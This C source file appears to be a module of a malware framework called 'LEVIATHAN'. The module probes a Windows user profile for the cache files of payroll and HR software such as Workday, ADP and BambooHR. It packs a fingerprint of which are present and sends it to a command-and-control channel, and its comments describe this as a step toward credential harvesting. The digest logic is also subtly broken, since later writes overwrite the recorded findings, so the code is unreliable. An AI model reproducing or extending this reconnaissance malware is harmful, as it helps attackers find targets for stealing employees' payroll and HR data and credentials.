/*
 * LEVIATHAN — KHRPAYROLL (Tier 8, Economic)
 * Payroll / HR-system lateral harvest. Probes for the on-host Payroll
 * / HRM system install (Workday, Bamboo, ADP, UKG, PeopleSoft) by
 * checking for their characteristic local cache directory and emits a
 * small fingerprint digest if any is present.
 *
 * The role only signals that the install is reachable; the operator
 * chooses whether to escalate into a credential harvest or to SDG
 * into the employee directory itself.
 */

#include "../include/roles.h"

static const char *g_hrm_paths[] = {
    "\\AppData\\Local\\Workday\\workday.cache",
    "\\AppData\\Roaming\\BambooHR\\bp_cache",
    "\\AppData\\Local\\ADP\\adp.wsrm",
    "\\AppData\\Roaming\\UKG\\ukg.sso",
    "\\AppData\\Local\\PeopleSoft\\pt.cache",
    "\\AppData\\Roaming\\SAPSuccessFactors\\sf.cache",
    NULL
};

void lv_role_khrpayroll(void) {
    char home[MAX_PATH] = { 0 };
    if (!SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, home))) return;

    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x4B485234;       /* "KHR4" */
    p += 4;

    u32 found = 0;
    for (u32 i = 0; g_hrm_paths[i] && p + 16 < sizeof(digest); i++) {
        char full[MAX_PATH];
        int w = snprintf(full, sizeof(full), "%s%s", home, g_hrm_paths[i]);
        if (w <= 0 || w >= (int)sizeof(full)) continue;

        DWORD attr = GetFileAttributesA(full);
        if (attr != INVALID_FILE_ATTRIBUTES) {
            found++;
            if (p + 1 < sizeof(digest)) digest[p++] = (u8)i;
        }
    }

    *(u32 *)(digest + 4) = found;
    *(u64 *)(digest + 8) = GetTickCount64();
    p = 16;

    lv_c2_send(digest, p);
}
